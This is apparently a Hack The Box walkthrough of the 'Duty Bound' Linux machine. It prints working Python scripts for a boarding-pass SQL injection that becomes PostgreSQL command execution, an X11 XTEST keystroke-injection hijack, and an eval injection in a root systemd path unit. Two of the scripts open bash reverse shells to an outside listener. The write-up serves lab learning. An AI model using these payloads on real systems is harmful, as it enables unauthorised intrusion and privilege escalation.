---
title: "Duty Bound"
date: 2026-10-30
os: Linux
difficulty: Medium
platform: HTB
tags: [postgresql-rce, bcbp-sqli, x11-xtest-hijack, systemd-path-unit, eval-injection, privilege-escalation]
summary: "Error-based SQL injection through a crafted BCBP boarding pass for RCE as postgres, an X11/XTEST session hijack to a kiosk user, and root via an eval injection in a root systemd path unit."
---

[Duty Bound](https://app.hackthebox.com/machines/DutyBound)

## Reconnaissance

![](/assets/machines/dutybound/pasted-image-20261030122901.webp)

First thing we do is a connectivity check to see if we have a connection to the machine.

![](/assets/machines/dutybound/pasted-image-20261030123241.webp)

We can see the following ports open:

- 22
- 80
- 443

We run a version scan to see what versions are running behind those ports.

![](/assets/machines/dutybound/pasted-image-20261030123732.webp)

We can see the ports are running the latest versions of the services they use, so we will start enumerating the web service.

---

## Enumeration

![](/assets/machines/dutybound/pasted-image-20261030130526.webp)

We can see the page redirects to another domain called *airsnacks.htb*, so we add this domain to the `/etc/hosts` file.

![](/assets/machines/dutybound/pasted-image-20261030133101.webp)

We can see this site here.

![](/assets/machines/dutybound/pasted-image-20261030133151.webp)

We start fuzzing the site and we can see there are endpoints that seem to be an API.
Navigating through the web, we can see the following endpoints in the browse and cart sections.

![](/assets/machines/dutybound/pasted-image-20261030133446.webp)

![](/assets/machines/dutybound/pasted-image-20261030133511.webp)

We intercept the payment request and we can see a separate JSON structure with the field `raw:`.

![](/assets/machines/dutybound/pasted-image-20261030133935.webp)

Checking the source code, we can see the `initScanner` function always sends the raw data empty.
We also see it performs a `postJSON` to `/checkout/boarding-pass/verify`.

![](/assets/machines/dutybound/pasted-image-20261030134240.webp)

We will try some injections (SQL and non-SQL), since the application seems to be checking information against a SQL database.

![](/assets/machines/dutybound/pasted-image-20261030134811.webp)

I tried a simple SQL injection but the server always returns a BCBP-format error code.
So we will generate a valid BCBP code and send the data again.

![](/assets/machines/dutybound/pasted-image-20261030135108.webp)

Now we can see the error code is different: it's asking for conditional data.

![](/assets/machines/dutybound/pasted-image-20261030135332.webp)

Replacing the last three zeros, I entered the conditional data but the error code persisted.
So we will create a Python script to build the BCBP code with the conditional section, using the Python `bcbp` library.

```python
#!/usr/bin/env python3
import requests, urllib3
urllib3.disable_warnings()

URL    = "https://airsnacks.htb/checkout/boarding-pass/verify"
COOKIE = {"session": "eyJjYXJ0Ijp7IkJFUi1QQlItNCI6MX0sImNhcnRfaWQiOiJjXzg3Yzk2OTQxY2EifQ.auSOXQ.-6mFXxAhshkSB361WuJZW1wVNR0"}   

def h2(n):                      # longitud -> 2 chars hex mayúscula (ej 5 -> '05')
    return format(n, "02X")

def pad(s, n):                  # campo de ancho fijo, relleno con espacios
    return (str(s) + " " * n)[:n]

def build_bcbp(name="SMITH/JOHN", pnr="ABC123", frm="JFK", to="LAX",
               carrier="AA", flight="1234", date="303", comp="Y",
               seat="014A", seq="0042", status="1",
               version="6", unique="", repeated="", airline=""):
    # --- sección mandatory (anchos fijos del estándar IATA 792) ---
    mandatory = (
        "M" "1"
        + pad(name, 20) + "E" + pad(pnr, 7)
        + pad(frm, 3) + pad(to, 3) + pad(carrier, 3)
        + pad(flight, 5) + pad(date, 3)
        + comp + pad(seat, 4) + pad(seq, 5) + status
    )
    # --- sección condicional: cada bloque lleva su tamaño en hex delante ---
    structured = ">" + version + h2(len(unique)) + unique + h2(len(repeated)) + repeated + airline
    cond_size  = h2(len(structured))     # tamaño total de la variable
    return mandatory + cond_size + structured

def send(raw):
    r = requests.post(URL, cookies=COOKIE, json={"raw": raw}, verify=False)
    print("[>]", repr(raw))
    print("[<]", r.status_code, r.text, "\n")
    return r

if __name__ == "__main__":
    raw = build_bcbp(version="6", unique=" WW7025BAA ", repeated="000", airline="")
    send(raw)
```

When we run the script we can see it returns a different error code, so the BCBP code is correct.

![](/assets/machines/dutybound/pasted-image-20261030141044.webp)

![](/assets/machines/dutybound/pasted-image-20261030141147.webp)

We can see the following response with some flight data.
After a while modifying the script, we get an error-based SQL injection.

![](/assets/machines/dutybound/pasted-image-20261030163813.webp)

We can see the database is `airsnacks`.

---

## Foothold: SQL injection → RCE as the postgres user

After a while enumerating the database, we found that we have the `pg_execute_server_program` permission, which means we can execute commands.

![](/assets/machines/dutybound/pasted-image-20261030170906.webp)

We set up a listener to try to get a reverse shell with this final script:

![](/assets/machines/dutybound/pasted-image-20261030171030.webp)

```python
#!/usr/bin/env python3
import requests, urllib3
urllib3.disable_warnings()

URL    = "https://airsnacks.htb/checkout/boarding-pass/verify"
COOKIE = {"session": "eyJjYXJ0Ijp7IkJFUi1QQlItNCI6MX0sImNhcnRfaWQiOiJjXzg3Yzk2OTQxY2EifQ.auSOXQ.-6mFXxAhshkSB361WuJZW1wVNR0"}   

def h2(n):                      # longitud -> 2 chars hex mayúscula (ej 5 -> '05')
    return format(n, "02X")

def pad(s, n):                  # campo de ancho fijo, relleno con espacios
    return (str(s) + " " * n)[:n]

def build_bcbp(name="SMITH/JOHN", pnr="ABC123", frm="JFK", to="LAX",
               carrier="AA", flight="1234", date="303", comp="Y",
               seat="014A", seq="0042", status="1",
               version="6", unique="", repeated="", airline=""):
    # --- sección mandatory (anchos fijos del estándar IATA 792) ---
    mandatory = (
        "M" "1"
        + pad(name, 20) + "E" + pad(pnr, 7)
        + pad(frm, 3) + pad(to, 3) + pad(carrier, 3)
        + pad(flight, 5) + pad(date, 3)
        + comp + pad(seat, 4) + pad(seq, 5) + status
    )
    # --- sección condicional: cada bloque lleva su tamaño en hex delante ---
    structured = ">" + version + h2(len(unique)) + unique + h2(len(repeated)) + repeated + airline
    cond_size  = h2(len(structured))     # tamaño total de la variable
    return mandatory + cond_size + structured

def send(raw):
    r = requests.post(URL, cookies=COOKIE, json={"raw": raw}, verify=False)
    print("[>]", repr(raw))
    print("[<]", r.status_code, r.text, "\n")
    return r

if __name__ == "__main__":
    raw = build_bcbp(frm="JFK", to="LHR", carrier="BA", unique=" WW7025BBA ", repeated="000",airline="x'); CREATE TABLE IF NOT EXISTS pwn(o text); COPY pwn FROM PROGRAM $$bash -c \"bash -i >& /dev/tcp/10.10.14.254/4444 0>&1\"$$; --")
    send(raw)
```

And as we can see, we got a shell as the user `postgres`.

![](/assets/machines/dutybound/pasted-image-20261030171150.webp)

---

## Privilege escalation: postgres → dutyfree-kiosk via X11/XTEST (user.txt), then root via a systemd path unit

### X11 session hijack via XTEST → dutyfree-kiosk (user.txt)

![](/assets/machines/dutybound/pasted-image-20261030171734.webp)

Enumerating the home directory, we can see the user `dutyfree` has a folder, but we don't have permission to read its contents.

![](/assets/machines/dutybound/pasted-image-20261030173647.webp)

In the `/tmp` directory we found a file called `serverauth` that we have no access to.
Then, using linpeas, we found a process running a graphical session as the user `dutyfree-kiosk`.

![](/assets/machines/dutybound/pasted-image-20261030174319.webp)

![](/assets/machines/dutybound/pasted-image-20261030184324.webp)

Using the display, we take a screenshot of the user's session.

![](/assets/machines/dutybound/pasted-image-20261030174425.webp)

Then, with penelope, we download it.

![](/assets/machines/dutybound/pasted-image-20261030174501.webp)

If we open the screenshot, we can see the home page of airsnacks.

![](/assets/machines/dutybound/pasted-image-20261030174541.webp)

This confirms there is an active session from this user.
The X server was started with `-auth`, so in theory you need the magic cookie in `/tmp/serverauth.XXXXXX` to talk to it, and as `postgres` we **cannot** read that file (it's `0600`, owned by `dutyfree-kiosk`). However, querying the display still worked without any cookie:

![](/assets/machines/dutybound/pasted-image-20261030180224.webp)

This tells us the server's access control is effectively disabled, and every local user can connect to session `:0`. The session also does not distinguish who is accessing it.
The X11 **XTEST** extension lets a client inject fake keyboard and mouse events as if they came from a real device. Those events are delivered to whatever window currently has focus. Because the kiosk's focused window is Firefox _running as `dutyfree-kiosk`_, anything we type lands in that user's application, so we are effectively driving a GUI as `dutyfree-kiosk` without ever authenticating as them.

So, with the following script (which I built with the help of AI), we can get a reverse shell:

```python
import time
from Xlib import X, XK, display
from Xlib.ext import xtest

d = display.Display(':0')
def _code(n): return d.keysym_to_keycode(XK.string_to_keysym(n))
CTRL, SHIFT, ALT = _code('Control_L'), _code('Shift_L'), _code('Alt_L')

def tap(name, ctrl=False, shift=False, alt=False):
    if ctrl:  xtest.fake_input(d, X.KeyPress, CTRL)
    if alt:   xtest.fake_input(d, X.KeyPress, ALT)
    if shift: xtest.fake_input(d, X.KeyPress, SHIFT)
    c = _code(name)
    xtest.fake_input(d, X.KeyPress, c); d.sync(); time.sleep(0.03)
    xtest.fake_input(d, X.KeyRelease, c)
    if shift: xtest.fake_input(d, X.KeyRelease, SHIFT)
    if alt:   xtest.fake_input(d, X.KeyRelease, ALT)
    if ctrl:  xtest.fake_input(d, X.KeyRelease, CTRL)
    d.sync(); time.sleep(0.05)

SPECIAL = {' ':'space','/':'slash','.':'period',':':'colon','-':'minus',
 '_':'underscore','~':'asciitilde','>':'greater','&':'ampersand','|':'bar',
 "'":'apostrophe','(':'parenleft',')':'parenright','\n':'Return',
 ';':'semicolon','=':'equal','$':'dollar','"':'quotedbl','@':'at','<':'less'}
NEEDSHIFT = set('~>&|():_$"@<')

def type_str(s):
    for ch in s:
        if ch.isalnum(): tap(ch, shift=ch.isupper())
        elif ch in SPECIAL: tap(SPECIAL[ch], shift=(ch in NEEDSHIFT))
        time.sleep(0.02)

print("[*] Ctrl+Alt+T -> xterm ...")
time.sleep(1)
tap('t', ctrl=True, alt=True)
time.sleep(3)                 # espera a que abra y tome foco
type_str("bash -c 'bash -i >& /dev/tcp/10.10.14.254/5555 0>&1'\n")
print("[*] payload enviado")
```

We set up a listener.

![](/assets/machines/dutybound/pasted-image-20261030181634.webp)

And we run the script.

![](/assets/machines/dutybound/pasted-image-20261030181700.webp)

And we can see we get the shell as the user.

![](/assets/machines/dutybound/pasted-image-20261030181715.webp)

And we get the user flag.

![](/assets/machines/dutybound/pasted-image-20261030181852.webp)

---

### `eval` command injection in a root systemd path unit (writable `pos-ops` CSV) → root

![](/assets/machines/dutybound/pasted-image-20261030184948.webp)

Enumerating the system, we can see our user is in a group called `pos-ops`.

![](/assets/machines/dutybound/pasted-image-20261030185046.webp)

We can see only one file and one directory owned by this group.

![](/assets/machines/dutybound/pasted-image-20261030185131.webp)

We also found files we can write to.
The CSV revealed a **systemd path unit** watching it, wired to a service:

![](/assets/machines/dutybound/pasted-image-20261030185736.webp)

![](/assets/machines/dutybound/pasted-image-20261030185806.webp)

This service is executed every time the CSV is modified.

```sh
#!/bin/bash
set -euo pipefail

RATES="/opt/vrs/data/duty-rates.csv"

[ -s "$RATES" ] || exit 0

# Validate CSV
lineno=0
while IFS=, read -r tax_class duty_pct vat_pct; do
    (( ++lineno ))

    if [[ -z "$tax_class" || -z "$duty_pct" || -z "$vat_pct" ]]; then
        echo "apply-duty-rates: line $lineno: missing field" >&2
        exit 1
    fi

    if ! [[ "$duty_pct" =~ ^[0-9]+$ && "$vat_pct" =~ ^[0-9]+$ ]]; then
        echo "apply-duty-rates: line $lineno: rate must be numeric" >&2
        exit 1
    fi

    eval "${tax_class}=${duty_pct}"

done < "$RATES"

for req in SPIRITS WINE BEER SNACKS CONFECTIONERY; do
    if [[ -z "${!req:-}" ]]; then
        echo "apply-duty-rates: required category ${req} not in file" >&2
        exit 1
    fi
done

# Replace table
psql -v ON_ERROR_STOP=1 -qc \
    "DELETE FROM duty_rate; COPY duty_rate FROM PROGRAM 'cat $RATES' WITH (FORMAT csv);"

# Refresh checkout
systemctl restart airsnacksdf
```

This script waits for the CSV file to be modified and then evaluates `tax_class` and `duty_pct`. For a normal entry that would be something like `A=1`, but because `eval` re-parses its argument as a shell command, whatever we place after `tax_class` is executed. Since the unit does not drop privileges, the service runs as root, so our injected command runs as root too.

![](/assets/machines/dutybound/pasted-image-20261030190012.webp)

We create a new class called `A` and then use the script to copy a SUID-root shell to `/tmp`.

![](/assets/machines/dutybound/pasted-image-20261030190145.webp)

And after modifying the CSV file, we can see we get the `rootbash` shell in the `/tmp` directory.

![](/assets/machines/dutybound/pasted-image-20261030190253.webp)

And we can see we get a root shell.

![](/assets/machines/dutybound/pasted-image-20261030190317.webp)

Flag captured!

---

## Reflection

- Learned how to perform an X11 user-session takeover: when a display's access control is disabled, any local user can connect to `:0` and use the XTEST extension to inject input into whatever window has focus, driving applications as the session's owner without ever authenticating.
- Reached error-based SQL injection by crafting a valid IATA BCBP boarding-pass code (mandatory + conditional sections) so the server would parse our payload instead of rejecting it with a format error.
- Abused an `eval` in a root-run systemd path unit: a world-/group-writable CSV feeding `eval "${tax_class}=${duty_pct}"` turns a data file into arbitrary command execution as root.
